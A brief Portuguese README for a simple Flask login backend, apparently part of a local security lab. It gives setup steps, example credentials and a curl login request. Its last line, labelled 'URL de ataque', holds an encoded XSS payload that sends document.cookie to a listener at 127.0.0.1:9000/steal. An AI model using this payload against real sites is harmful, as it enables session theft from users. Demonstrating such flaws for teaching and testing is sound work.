# Backend Python de Login

Aplicação Flask muito simples para validar usuário e senha via POST `/login`.

## Como usar

1. Instale dependências:

```bash
cd backend
python3 -m pip install -r requirements.txt
```

2. Crie ou ajuste o `.env` na raiz do projeto:

```ini
BACKEND_PORT=5000
LOGIN_USER=admin
LOGIN_PASSWORD=senha123
```

3. Rode o servidor:

```bash
python3 app.py
```

4. Faça login via HTTP POST:

```bash
curl -X POST http://localhost:5000/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"senha123"}'
```


URL de ataque: http://localhost:8080/index.html?msg=%3Cimg%20src%3Dx%20onerror%3D%22new%20Image().src%3D'http%3A%2F%2F127.0.0.1%3A9000%2Fsteal%3Fcookie%3D'%2Bdocument.cookie%22%3E
